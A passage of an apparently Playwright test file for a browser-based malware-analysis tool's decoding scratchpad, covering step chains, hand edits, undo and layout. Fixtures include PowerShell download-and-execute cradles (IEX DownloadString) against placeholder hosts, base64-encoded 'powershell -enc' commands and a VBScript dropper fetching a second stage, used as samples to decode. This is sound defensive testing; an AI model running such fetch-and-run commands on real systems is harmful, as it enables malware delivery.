  test('a hand edit undone or reverted before its run reaches the step: the box shows the result again', async ({ page }) => {
    await openScratchpad(page);
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'abc def' }); });
    await settle(page);
    await addStep(page, 'reverse');
    await addStep(page, 'reverse');
    await page.evaluate(() => {
      (window as any).__copied = [];
      (window as any).app._copyToClipboard = (t: string) => { (window as any).__copied.push(t); };
    });
    // Step 1's box, its Copy, its output and step 2's, as they are now.
    const look = () => page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      const c = document.querySelectorAll('#scratch-root .sp-step')[0];
      const ta = c.querySelector('.sp-out textarea') as HTMLTextAreaElement;
      const copy = c.querySelector('.sp-out-bar > .sp-btn') as HTMLButtonElement;
      (window as any).__copied.length = 0;
      copy.click();
      const out = (i: number) => { const v = app._scratchOutput(s, i); return v ? v.text : null; };
      return { box: ta.value, stale: c.classList.contains('is-stale'), readOnly: ta.readOnly, copyOff: copy.disabled,
        copied: (window as any).__copied.slice(), out1: out(0), out2: out(1) };
    });
    const fresh = { box: 'fed cba', stale: false, readOnly: false, copyOff: false, copied: ['fed cba'], out1: 'fed cba', out2: 'abc def' };
    for (const act of ['Undo', 'Revert']) {
      // The edit committed, its run asked for and not yet at step 1; then
      // the badge's button, in the same task.
      const held = await page.evaluate((act) => {
        const app = (window as any).app, s = app._scratchCurrent;
        const c = document.querySelectorAll('#scratch-root .sp-step')[0];
        const ta = c.querySelector('.sp-out textarea') as HTMLTextAreaElement;
        ta.focus();
        ta.value = 'fed cbaQ';
        ta.dispatchEvent(new Event('input', { bubbles: true }));
        ta.dispatchEvent(new Event('blur'));
        const btn = Array.from(c.querySelectorAll('.sp-badge-act')).find(b => b.textContent === act) as HTMLButtonElement;
        const was = { held: s.held === s.recipe.steps[0].id, button: !!btn };
        btn.click();
        return was;
      }, act);
      expect(held).toEqual({ held: true, button: true });
      expect(await look()).toEqual(fresh);
      await settle(page);
      expect(await look()).toEqual(fresh);
      expect(await page.evaluate(() => (window as any).app._scratchCurrent.recipe.steps[0].edit)).toBe(null);
    }
  });

  test('with the input card current, a new input makes the side panel stale until its run is done', async ({ page }) => {
    await openScratchpad(page);
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'get http://old.example.invalid/a' }); });
    await settle(page);
    await addStep(page, 'reverse');
    await page.evaluate(() => {
      const app = (window as any).app;
      (window as any).__copied = [];
      app._copyToClipboard = (t: string) => { (window as any).__copied.push(t); };
      app._scratchSelect(app._scratchCurrent, -1);
    });
    const side = page.locator('#scratch-root .sp-side');
    for (const how of ['run', 'typed']) {
      const OLD = how === 'run' ? 'old' : 'new';
      const NEW = how === 'run' ? 'new' : 'other';
      await expect(side.locator('.sp-ioc-val')).toHaveText([`http://${OLD}.example.invalid/${OLD === 'old' ? 'a' : 'b'}`]);
      const d = await page.evaluate(({ how, NEW }) => {
        const app = (window as any).app, s = app._scratchCurrent;
        const text = `get http://${NEW}.example.invalid/${NEW === 'new' ? 'b' : 'c'}`;
        if (how === 'run') app._scratchSetInput(s, { text });
        else {
          const ta = document.querySelector('#scratch-root .sp-input-card textarea') as HTMLTextAreaElement;
          ta.focus();
          ta.value = text;
          ta.dispatchEvent(new Event('input', { bubbles: true }));
          ta.dispatchEvent(new Event('blur'));
        }
        const sd = s.els.side;
        (window as any).__copied.length = 0;
        for (const li of sd.querySelectorAll('.sp-ioc')) (li as HTMLElement).click();
        const btns = Array.from(sd.querySelectorAll('button')) as HTMLButtonElement[];
        return { current: s.current, running: !!s.runP || !!s.timer, stale: sd.classList.contains('is-stale'),
          buttonsOn: btns.filter(b => !b.disabled).length, copied: (window as any).__copied.slice() };
      }, { how, NEW });
      expect(d).toEqual({ current: -1, running: true, stale: true, buttonsOn: 0, copied: [] });
      await settle(page);
      await expect(side).not.toHaveClass(/is-stale/);
      await expect(side.locator('.sp-ioc-val')).toHaveText([`http://${NEW}.example.invalid/${NEW === 'new' ? 'b' : 'c'}`]);
    }
    // A run that leaves the input as it is: the panel stays current.
    const kept = await page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      (s.cards.get(s.recipe.steps[0].id).on as HTMLElement).click();
      return s.els.side.classList.contains('is-stale');
    });
    expect(kept).toBe(false);
    await settle(page);
  });

  test('a box held for its own hand edit goes stale when another change replaces that run', async ({ page }) => {
    await openScratchpad(page);
    const setup = async () => {
      await page.evaluate(() => {
        const app = (window as any).app, s = app._scratchCurrent;
        s.recipe.steps.slice().forEach((st: any) => app._scratchRemoveStep(s, st.id));
        app._scratchSetInput(s, { text: 'hello world' });
        app._scratchAddStep(s, 'replace', { find: 'o', with: '0' });
        app._scratchAddStep(s, 'reverse', {});
      });
      await settle(page);
      expect(await stepText(page, 2)).toBe('dlr0w 0lleh');
    };
    for (const how of ['input', 'off', 'param', 'typed']) {
      await setup();
      const d = await page.evaluate((how) => {
        const app = (window as any).app, s = app._scratchCurrent;
        const cards = document.querySelectorAll('#scratch-root .sp-step');
        const ta = cards[1].querySelector('.sp-out textarea') as HTMLTextAreaElement;
        // A hand edit in step 2, committed: its box is held for it.
        ta.focus();
        ta.value = 'dlr0w 0llehQ';
        ta.dispatchEvent(new Event('input', { bubbles: true }));
        ta.dispatchEvent(new Event('blur'));
        const held = { held: s.held === s.recipe.steps[1].id, readOnly: ta.readOnly, stale: cards[1].classList.contains('is-stale') };
        // Another change, in the same task.
        if (how === 'input') app._scratchSetInput(s, { text: 'other text' });
        else if (how === 'off') (s.cards.get(s.recipe.steps[0].id).on as HTMLElement).click();
        else {
          const el = (how === 'param' ? cards[0].querySelector('.sp-param-text input') : cards[0].querySelector('.sp-out textarea')) as HTMLInputElement;
          el.value += 'r';
          el.dispatchEvent(new Event('input', { bubbles: true }));
        }
        const copy = cards[1].querySelector('.sp-out-bar > .sp-btn') as HTMLButtonElement;
        return { before: held, after: { held: s.held, readOnly: ta.readOnly, stale: cards[1].classList.contains('is-stale'), copyOff: copy.disabled, out: app._scratchOutput(s, 1) } };
      }, how);
      expect(d.before).toEqual({ held: true, readOnly: false, stale: false });
      expect(d.after).toEqual({ held: null, readOnly: true, stale: true, copyOff: true, out: null });
      await settle(page);
      // The edit is the one that was made, once.
      expect(await page.evaluate(() => (window as any).app._scratchCurrent.recipe.steps[1].edit.splices.map((x: any) => x.ins))).toEqual(['Q']);
    }
  });

  test('the selection\'s picker closes when its output goes stale, and nothing is made from that text', async ({ page }) => {
    await openScratchpad(page);
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'hello QUJD world' }); });
    await settle(page);
    await addStep(page, 'find and replace');
    const find = page.locator('#scratch-root .sp-step').nth(0).locator('.sp-param-text input').first();
    await find.fill('hello');
    await settle(page);
    await addStep(page, 'case');
    const card = page.locator('#scratch-root .sp-step').nth(1);
    const ta = card.locator('.sp-out textarea');
    await ta.evaluate((el: HTMLTextAreaElement) => { const i = el.value.indexOf('qujd'); el.focus(); el.setSelectionRange(i, i + 4); el.dispatchEvent(new Event('select')); });
    const bar = page.locator('#scratch-root .sp-selbar');
    await expect(bar).toBeVisible();
    await bar.locator('button', { hasText: 'Decode with' }).click();
    await expect(page.locator('#scratch-root .sp-picker')).toHaveCount(1);
    // Step 1's find emptied: step 2 goes stale (it will wait), at once.
    const now = await find.evaluate((el: HTMLInputElement) => {
      el.value = '';
      el.dispatchEvent(new Event('input', { bubbles: true }));
      const c = document.querySelectorAll('#scratch-root .sp-step')[1];
      return { picker: document.querySelectorAll('#scratch-root .sp-picker').length, stale: c.classList.contains('is-stale'), inCard: c.contains(document.activeElement) };
    });
    expect(now).toEqual({ picker: 0, stale: true, inCard: true });
    await settle(page);
    await expect(card).toHaveClass(/is-waiting/);
    await expect(bar).toBeHidden();
    // Asked for all the same (Alt+D, or a call): nothing is made.
    await page.keyboard.press('Alt+KeyD');
    await expect(page.locator('#scratch-root .sp-picker')).toHaveCount(0);
    await page.evaluate(() => { const app = (window as any).app; app._scratchApplySel(app._scratchCurrent, 'from-base64', {}, 'replace'); });
    await settle(page);
    expect(await page.evaluate(() => (window as any).app._scratchCurrent.recipe.steps.map((st: any) => [st.op, !!st.scope]))).toEqual([['replace', false], ['case', false]]);
  });

  test('a box is measured on itself: no other element is laid out to set its height', async ({ page }) => {
    await openScratchpad(page);
    const ta = page.locator('#scratch-root .sp-input-card .sp-out textarea');
    const px = (lines: number) => ta.evaluate((el, lines) => {
      const cs = getComputedStyle(el);
      const n = (k: string) => parseFloat((cs as any)[k]) || 0;
      return lines * n('lineHeight') + n('paddingTop') + n('paddingBottom') + n('borderTopWidth') + n('borderBottomWidth');
    }, lines);
    const reads = () => page.evaluate(() => (window as any).app._scratchCurrent.fitReads);
    // Every text area in the scratchpad is an output box.
    const others = () => page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root textarea, #scratch-root .sp-measure'))
      .filter(el => !el.parentElement!.closest('.sp-out')).length);
    const r0 = await reads();
    expect(typeof r0).toBe('number');
    await ta.fill(Array.from({ length: 6 }, (_, i) => 'line ' + i).join('\n'));
    await settle(page);
    expect(await reads()).toBe(r0 + 1);
    expect(Math.abs(await ta.evaluate(el => el.getBoundingClientRect().height) - await px(6))).toBeLessThan(1);
    await addStep(page, 'reverse');
    // The step's box is measured once; the input's text did not change.
    expect(await reads()).toBe(r0 + 2);
    const out = page.locator('#scratch-root .sp-step').nth(0).locator('.sp-out textarea');
    expect(Math.abs(await out.evaluate(el => el.getBoundingClientRect().height) - await px(6))).toBeLessThan(1);
    // Expanded, then back: one measure for the way back.
    await page.locator('#scratch-root .sp-step').nth(0).locator('.sp-expand').click();
    await page.locator('#scratch-root .sp-step').nth(0).locator('.sp-expand').click();
    expect(await reads()).toBe(r0 + 3);
    expect(Math.abs(await out.evaluate(el => el.getBoundingClientRect().height) - await px(6))).toBeLessThan(1);
    expect(await others()).toBe(0);
  });

  test('expand: the box fills the column, and stays so when a step is added elsewhere; again, back to the cap', async ({ page }) => {
    await recipeOf(page, 3, 30);
    const card = page.locator('#scratch-root .sp-step').nth(1);
    const ta = card.locator('.sp-out textarea');
    const capH = await ta.evaluate(el => el.getBoundingClientRect().height);
    await card.locator('.sp-expand').click();
    const fill = () => card.evaluate((el) => {
      const m = document.querySelector('#scratch-root .sp-main') as HTMLElement;
      const mr = m.getBoundingClientRect(), r = el.getBoundingClientRect();
      return { h: r.height, room: m.clientHeight, inside: r.top >= mr.top && r.bottom <= mr.bottom,
        box: (el.querySelector('.sp-out textarea') as HTMLElement).getBoundingClientRect().height };
    });
    const f = await fill();
    expect(f.inside).toBe(true);
    expect(f.h).toBeGreaterThan(f.room - 30);
    expect(f.h).toBeLessThanOrEqual(f.room);
    expect(f.box).toBeGreaterThan(capH);
    await expect(card.locator('.sp-expand')).toHaveAttribute('aria-pressed', 'true');
    // A step added after step 1: the expanded card is the same, and as tall.
    await page.locator('#scratch-root .sp-step').nth(0).focus();
    await addStep(page, 'case');
    expect(await cardMarks(page)).toEqual([0, -1, 1, 2]);
    const moved = page.locator('#scratch-root .sp-step').nth(2);
    expect(Math.round(await moved.locator('.sp-out textarea').evaluate(el => el.getBoundingClientRect().height))).toBe(Math.round(f.box));
    await expect(moved.locator('.sp-expand')).toHaveAttribute('aria-pressed', 'true');
    // Its text changed (the new step is before it): still expanded.
    expect(await stepText(page, 3)).not.toBe('');
    await moved.locator('.sp-expand').click();
    expect(Math.round(await moved.locator('.sp-out textarea').evaluate(el => el.getBoundingClientRect().height))).toBe(Math.round(capH));
    await expect(moved.locator('.sp-expand')).toHaveAttribute('aria-pressed', 'false');
  });

  test('a step\'s time is shown from 100 ms', async ({ page }) => {
    await recipeOf(page, 1);
    const status = page.locator('#scratch-root .sp-step').nth(0).locator('.sp-step-status');
    await expect(status).toContainText('3 lines');
    await expect(status).not.toContainText(/\d ms/);
    await page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      s.results[0] = Object.assign({}, s.results[0], { ms: 1234 });
      app._scratchPaintResult(s, 0);
    });
    await expect(status).toContainText('1,234 ms');
  });

  test('paste, add steps, see each output and the indicators beside it', async ({ page }) => {
    await openScratchpad(page);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(true);
    const cmd = "IEX (New-Object Net.WebClient).DownloadString('http://paste.example.invalid/a.ps1')";
    const b64 = Buffer.from(cmd, 'utf16le').toString('base64');
    // A paste on the page fills the empty input.
    await page.evaluate((text) => {
      const ev = new Event('paste', { bubbles: true, cancelable: true }) as any;
      ev.clipboardData = { files: [], items: [], types: ['text/plain'], getData: (t: string) => (t === 'text/plain' ? text : '') };
      document.body.dispatchEvent(ev);
    }, 'powershell -enc ' + b64);
    await settle(page);
    await expect(page.locator('#scratch-root .sp-input-card textarea')).toHaveValue('powershell -enc ' + b64);
    // The hint panel recognises the blob.
    await expect(page.locator('#scratch-root .sp-hint', { hasText: 'Extract the Base64 blob' })).toBeVisible();
    await addStep(page, 'extract');
    expect(await stepText(page, 1)).toBe(b64);
    await addStep(page, 'encodedcommand');
    expect(await stepText(page, 2)).toBe(cmd);
    await expect(page.locator('#scratch-root .sp-ioc-val', { hasText: 'http://paste.example.invalid/a.ps1' })).toBeVisible();
    // The workspace has the scratchpad as an entry of its own.
    const tiles = await page.evaluate(() => (window as any).app.workspace.entries.map((e: any) => e.kind));
    expect(tiles).toEqual(['scratchpad']);
    // A failed step says why, and the steps after it wait.
    await page.evaluate(() => {
      const ta = document.querySelector('#scratch-root .sp-input-card textarea') as HTMLTextAreaElement;
      ta.value = 'powershell -enc ###';
      ta.dispatchEvent(new Event('input', { bubbles: true }));
    });
    await settle(page);
    await expect(page.locator('#scratch-root .sp-step').nth(0).locator('.sp-step-status')).toContainText('Nothing of that kind');
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-step-status')).toContainText('Waiting for step 1');
  });

  test('a selection in a viewer goes to a new scratchpad; Back to the file from its link', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/ps-obfuscation.ps1');
    const iocs = await page.evaluate(() => (window as any).app.findings.interestingStrings.length);
    const picked = await selectInViewer(page, "$cmd1 = 'Inv' + 'oke' + '-Web' + 'Req' + 'uest'");
    expect(picked).toBe("$cmd1 = 'Inv' + 'oke' + '-Web' + 'Req' + 'uest'");
    await expect(page.locator('.loupe-scratch-chip')).toBeVisible();
    await page.click('.loupe-scratch-chip');
    await settle(page);
    await expect(page.locator('#scratch-root .sp-input-card textarea')).toHaveValue(picked);
    await expect(page.locator('#scratch-root .sp-from')).toContainText('selection of ps-obfuscation.ps1');
    await addStep(page, 'fold');
    expect(await stepText(page, 1)).toBe("$cmd1 = 'Invoke-WebRequest'");
    const kinds = await page.evaluate(() => (window as any).app.workspace.entries.map((e: any) => e.kind + ':' + e.name));
    expect(kinds).toEqual(['file:ps-obfuscation.ps1', 'scratchpad:Scratchpad · selection of ps-obfuscation.ps1']);
    // The "from" link shows the file again; the scratchpad stays in the workspace.
    await page.click('#scratch-root .sp-from-link');
    await settle(page);
    expect(await page.evaluate(() => (window as any).app._fileMeta.name)).toBe('ps-obfuscation.ps1');
    // The file's analysis is as it was.
    expect(await page.evaluate(() => (window as any).app.findings.interestingStrings.length)).toBe(iocs);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(false);
    await page.click('#btn-ws');
    await page.locator('.ws-tile', { hasText: 'Scratchpad' }).locator('.ws-tile-open').click();
    await settle(page);
    expect(await stepText(page, 1)).toBe("$cmd1 = 'Invoke-WebRequest'");
  });

  test('Auto lays Loupe\'s layers down as steps the analyst can change', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/encoded-powershell.bat');
    await page.click('#btn-scratchpad');
    await settle(page);
    await page.click('#scratch-root .sp-auto');
    await settle(page);
    const ops = await page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(e => (e as HTMLElement).dataset.op));
    expect(ops).toEqual(['from-base64', 'from-utf16']);
    expect(await stepText(page, 2)).toBe("IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/payload.ps1')");
    await expect(page.locator('#scratch-root .sp-step').nth(0).locator('.sp-badge-scope')).toContainText('on a selection');
    // An ordinary step: switch it off and the next one reads its input.
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-toggle input').uncheck();
    await settle(page);
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-step-status')).toContainText('Off');
  });

  test('Auto on a VBScript dropper: one step, Loupe\'s VBScript evaluator', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/vbs-chr-strreverse.vbs');
    await page.click('#btn-scratchpad');
    await settle(page);
    await page.click('#scratch-root .sp-auto');
    await settle(page);
    const ops = await page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(e => (e as HTMLElement).dataset.op));
    expect(ops).toEqual(['deob-vbs']);
    expect(await stepText(page, 1)).toContain('u = "https://downloads.example.invalid/stage2.ps1"');
    expect(await stepText(page, 1)).toContain('Set sh = CreateObject("WScript.Shell")');
  });

  test('a selection decoded in place, a hand edit, and the next step runs on the edit', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/vbs-chr-strreverse.vbs');
    await page.click('#btn-scratchpad');
    await settle(page);
    await addStep(page, 'character codes');
    expect(await stepText(page, 1)).toContain('u = "https://" & StrReverse("dilavni.elpmaxe.sdaolnwod")');
    // Select the reversed literal in step 1's output and reverse it in place.
    const ta = page.locator('#scratch-root .sp-step').nth(0).locator('textarea');
    await ta.evaluate((el: HTMLTextAreaElement) => {
      const at = el.value.indexOf('"dilavni');
      el.focus();
      el.setSelectionRange(at, at + '"dilavni.elpmaxe.sdaolnwod"'.length);
      el.dispatchEvent(new Event('select'));
    });
    await expect(page.locator('#scratch-root .sp-selbar')).toBeVisible();
    await page.locator('#scratch-root .sp-selbar button', { hasText: 'Reverse' }).click();
    await settle(page);
    expect(await stepText(page, 2)).toContain('StrReverse("downloads.example.invalid")');
    // Edit step 2's output by hand: take the StrReverse( … ) call away.
    await page.locator('#scratch-root .sp-step').nth(1).locator('textarea').evaluate((el: HTMLTextAreaElement) => {
      el.focus();
      el.value = el.value.replace('StrReverse("downloads.example.invalid")', '"downloads.example.invalid"');
      el.dispatchEvent(new Event('input', { bubbles: true }));
      el.blur();
    });
    await settle(page);
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-badge-edit')).toContainText('edited by hand');
    // Continue: fold the concatenation of the edited text.
    await addStep(page, 'fold string');
    expect(await stepText(page, 3)).toContain('u = "https://downloads.example.invalid" & Replace(');
    // Undo the edit: step 3 runs on the unedited text again.
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-badge-act', { hasText: 'Undo' }).click();
    await settle(page);
    expect(await stepText(page, 3)).toContain('u = "https://" & StrReverse("downloads.example.invalid")');
  });

  test('a step\'s output opens in the analyser as a file, with the way back to the chain', async ({ page }) => {
    await drop(page, 'examples/encoded-payloads/encoded-base64-pe.txt');
    await page.click('#btn-scratchpad');
    await settle(page);
    await addStep(page, 'extract');
    await addStep(page, 'from base64');
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-hex')).toBeVisible();
    await expect(page.locator('#scratch-root .sp-hint', { hasText: 'Windows program' })).toBeVisible();
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-open').click();
    await settle(page);
    const r = await page.evaluate(() => (window as any).__loupeTest.dumpResult());
    expect(r.dispatchId).toBe('pe');
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(false);
    const crumbs = await page.locator('#breadcrumbs .crumb').allTextContents();
    expect(crumbs[0]).toContain('Scratchpad');
    expect(crumbs[crumbs.length - 1]).toContain('scratchpad-step2.bin');
    await page.locator('#breadcrumbs .crumb').first().click();
    await settle(page);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(true);
    const ops = await page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(e => (e as HTMLElement).dataset.op));
    expect(ops).toEqual(['extract', 'from-base64']);
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-hex')).toContainText('4d 5a');
  });

  test('a 5 MB input leaves the page responsive', async ({ page }) => {
    await openScratchpad(page);
    const t = await page.evaluate(async () => {
      const app = (window as any).app;
      const s = app._scratchCurrent;
      // 5 MB of minified-looking script with a Base64 blob at the end.
      const line = 'var a=function(b){return b.split("").reverse().join("")};a("lleh"+"srewop");';
      let big = '';
      while (big.length < 5 * 1024 * 1024) big += line;
      big += '\nx="' + btoa('http://big.example.invalid/end') + '";';
      const t0 = performance.now();
      app._scratchSetInput(s, { text: big });
      const tSet = performance.now() - t0;
      return { tSet, len: big.length };
    });
    expect(t.len).toBeGreaterThan(5 * 1024 * 1024);
    await settle(page);
    // Too large to edit in place: shown read-only, used whole.
    await expect(page.locator('#scratch-root .sp-input-card .sp-cap')).toContainText('Too large to edit');
    // Steps over the big text: replace, then keep the last line.
    await addStep(page, 'find and replace');
    await page.locator('#scratch-root .sp-step').nth(0).locator('.sp-param-text input').first().fill('reverse');
    await settle(page);
    await addStep(page, 'slice');
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-param-text input').first().fill('-1');
    await settle(page);
    expect(await stepText(page, 2)).toBe('x="' + Buffer.from('http://big.example.invalid/end').toString('base64') + '";');
    // Typing into a step's parameter: each keystroke returns quickly
    // (the chain waits for a pause), and the chain then finishes.
    const field = page.locator('#scratch-root .sp-step').nth(0).locator('.sp-param-text input').nth(1);
    const t0 = Date.now();
    await field.pressSequentially('XYZ', { delay: 30 });
    const typing = Date.now() - t0;
    expect(typing).toBeLessThan(2000);
    const lag = await page.evaluate(async () => {
      // The event loop keeps turning while the chain runs.
      const worst: number[] = [];
      for (let i = 0; i < 20; i++) {
        const a = performance.now();
        await new Promise(r => setTimeout(r, 0));
        worst.push(performance.now() - a);
      }
      return Math.max(...worst);
    });
    expect(lag).toBeLessThan(1500);
    await settle(page);
    expect(await stepText(page, 2)).toContain('x="');
  });
});

// The scratchpad's keys and its undo history (`_scratchKey`, `_scratchUndo`).
test.describe('scratchpad: keys and undo', () => {
  test.beforeEach(async ({ page }) => { await gotoBundle(page); });

  const steps = (page: Page) => page.locator('#scratch-root .sp-step');

  // Input 'abc def', then Reverse, Find and replace (f -> F), Change case.
  async function threeSteps(page: Page): Promise<void> {
    await openScratchpad(page);
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'abc def' }); });
    await settle(page);
    await addStep(page, 'reverse');
    await addStep(page, 'find and replace');
    await steps(page).nth(1).locator('.sp-param-text input').nth(0).fill('f');
    await steps(page).nth(1).locator('.sp-param-text input').nth(1).fill('F');
    await settle(page);
    await addStep(page, 'change case');
    await page.evaluate(() => {
      document.querySelectorAll('#scratch-root .sp-step').forEach((el, k) => { (el as any).__k = k; });
    });
  }

  test('a key that types in a field is the field\'s: Alt+Backspace in a key field, Alt+Down in the input change nothing', async ({ page }) => {
    await openScratchpad(page);
    const input = page.locator('#scratch-root .sp-input-card textarea');
    await input.fill('abc');
    await settle(page);
    for (const q of ['reverse', 'xor', 'reverse', 'change case']) await addStep(page, q);
    const key = steps(page).nth(1).locator('.sp-param-text input').first();
    await key.click();
    await key.pressSequentially('4a');
    await settle(page);
    for (const k of ['Alt+Backspace', 'Alt+ArrowDown', 'Alt+ArrowUp', 'Alt+Shift+ArrowUp', 'Delete', 'Control+z']) {
      await page.keyboard.press(k);
      await settle(page);
      expect(await steps(page).count()).toBe(4);
      await expect(key).toBeFocused();
    }
    expect(await steps(page).nth(1).getAttribute('data-op')).toBe('xor');
    await input.focus();
    await page.keyboard.press('Alt+ArrowDown');
    await page.keyboard.press('Alt+Backspace');
    await settle(page);
    await expect(input).toBeFocused();
    expect(await steps(page).count()).toBe(4);
    // On the card, the same keys act.
    await steps(page).nth(1).focus();
    await page.keyboard.press('Alt+ArrowDown');
    expect(await focusAt(page)).toEqual({ card: -2, inside: true, tag: 'SECTION' });
    expect(await page.evaluate(() => (window as any).app._scratchCurrent.current)).toBe(2);
    await page.keyboard.press('Alt+Backspace');
    await settle(page);
    expect(await steps(page).count()).toBe(3);
  });

  test('on a card Delete removes the step; Ctrl+Z brings it back with its parameters and its hand edit, and redo removes it again', async ({ page }) => {
    await threeSteps(page);
    expect(await stepText(page, 2)).toBe('Fed cba');
    // A hand edit of step 2's output.
    const ta = steps(page).nth(1).locator('.sp-out textarea');
    await ta.click();
    await page.keyboard.press('End');
    await page.keyboard.type('!!');
    await steps(page).nth(1).focus();
    await settle(page);
    expect(await stepText(page, 2)).toBe('Fed cba!!');
    expect(await stepText(page, 3)).toBe('fed cba!!');
    await expect(steps(page).nth(1).locator('.sp-badge-edit')).toBeVisible();
    const undo = page.locator('#scratch-root .sp-undo');
    const redo = page.locator('#scratch-root .sp-redo');
    await expect(undo).toBeEnabled();
    await expect(undo).toHaveAttribute('title', /^Undo: hand edit of step 2/);
    await expect(redo).toBeDisabled();
    // Delete on the card.
    await page.keyboard.press('Delete');
    await settle(page);
    expect(await cardMarks(page)).toEqual([0, 2]);
    expect(await stepText(page, 2)).toBe('fed cba');
    expect(await focusAt(page)).toEqual({ card: 2, inside: true, tag: 'SECTION' });
    await expect(undo).toHaveAttribute('title', /^Undo: remove step 2, Find and replace/);
    // Ctrl+Z: back, with its parameters, its hand edit, and focus.
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await steps(page).count()).toBe(3);
    const back = steps(page).nth(1);
    expect(await back.getAttribute('data-op')).toBe('replace');
    expect(await back.locator('.sp-param-text input').nth(0).inputValue()).toBe('f');
    expect(await back.locator('.sp-param-text input').nth(1).inputValue()).toBe('F');
    await expect(back.locator('.sp-badge-edit')).toBeVisible();
    expect(await stepText(page, 2)).toBe('Fed cba!!');
    expect(await stepText(page, 3)).toBe('fed cba!!');
    await expect(back).toBeFocused();
    // The cards that stayed are the same elements.
    expect(await cardMarks(page)).toEqual([0, -1, 2]);
    await expect(redo).toBeEnabled();
    await expect(redo).toHaveAttribute('title', /^Redo: remove step 2/);
    // Redo, undo, the other redo key.
    await page.keyboard.press('Control+Shift+z');
    await settle(page);
    expect(await steps(page).count()).toBe(2);
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await steps(page).count()).toBe(3);
    await page.keyboard.press('Control+y');
    await settle(page);
    expect(await steps(page).count()).toBe(2);
    // By the button: the step back, its hand edit undone, the last step
    // taken away, the parameter written again into the kept card.
    await undo.click();
    await settle(page);
    await undo.click();
    await settle(page);
    expect(await stepText(page, 2)).toBe('Fed cba');
    await expect(steps(page).nth(1).locator('.sp-badge-edit')).toBeHidden();
    await undo.click();
    await settle(page);
    expect(await steps(page).count()).toBe(2);
    await page.evaluate(() => { (document.querySelectorAll('#scratch-root .sp-step')[1] as any).__kept = true; });
    await undo.click();
    await settle(page);
    expect(await steps(page).nth(1).locator('.sp-param-text input').nth(1).inputValue()).toBe('');
    expect(await steps(page).nth(1).evaluate(el => (el as any).__kept)).toBe(true);
    expect(await stepText(page, 2)).toBe('ed cba');
    await expect(steps(page).nth(1)).toBeFocused();
  });

  test('undo of a step moved, turned off, an XOR candidate taken; the input replaced whole comes back, typing in it is not undone', async ({ page }) => {
    await threeSteps(page);
    const undo = page.locator('#scratch-root .sp-undo');
    await steps(page).nth(2).locator('button[aria-label="Move step up"]').click();
    await settle(page);
    expect(await cardMarks(page)).toEqual([0, 2, 1]);
    await undo.click();
    await settle(page);
    expect(await cardMarks(page)).toEqual([0, 1, 2]);
    await steps(page).nth(0).locator('.sp-toggle input').uncheck();
    await settle(page);
    expect(await stepText(page, 3)).toBe('abc deF'.toLowerCase());
    await page.keyboard.press('Escape');
    await steps(page).nth(0).focus();
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await steps(page).nth(0).locator('.sp-toggle input').isChecked()).toBe(true);
    expect(await stepText(page, 3)).toBe('fed cba');
    expect(await cardMarks(page)).toEqual([0, 1, 2]);
    // The input replaced whole: undo puts the old one back.
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'xyz' }); });
    await settle(page);
    const input = page.locator('#scratch-root .sp-input-card textarea');
    expect(await input.inputValue()).toBe('xyz');
    await undo.click();
    await settle(page);
    expect(await input.inputValue()).toBe('abc def');
    expect(await stepText(page, 3)).toBe('fed cba');
    // Typed into the input: no entry, and undoing a step leaves it.
    await input.fill('typed');
    await settle(page);
    await addStep(page, 'reverse');
    await undo.click();
    await settle(page);
    expect(await input.inputValue()).toBe('typed');
    expect(await steps(page).count()).toBe(3);
    // The XOR candidate swap: undo makes it brute force again.
    await openScratchpad(page);
    const secret = "IEX (New-Object Net.WebClient).DownloadString('http://paste.example.invalid/a.ps1')";
    await page.locator('#scratch-root .sp-input-card textarea').fill(Buffer.from(secret).map(b => b ^ 0x4a).toString('hex'));
    await settle(page);
    await addStep(page, 'from hex');
    await addStep(page, 'xor brute');
    await steps(page).nth(1).locator('.sp-cand', { hasText: '0x4a' }).click();
    await settle(page);
    expect(await steps(page).nth(1).getAttribute('data-op')).toBe('xor');
    await page.locator('#scratch-root .sp-undo').click();
    await settle(page);
    expect(await steps(page).nth(1).getAttribute('data-op')).toBe('xor-brute');
    await expect(steps(page).nth(1).locator('.sp-cand').first()).toBeVisible();
  });

  test('an undo while a run or Auto is under way: nothing from before it is painted as current', async ({ page }) => {
    await threeSteps(page);
    // A parameter typed, its run still waiting for the pause: undone.
    await page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      const inp = document.querySelectorAll('#scratch-root .sp-step')[1].querySelectorAll('.sp-param-text input')[1] as HTMLInputElement;
      inp.value = 'QQ';
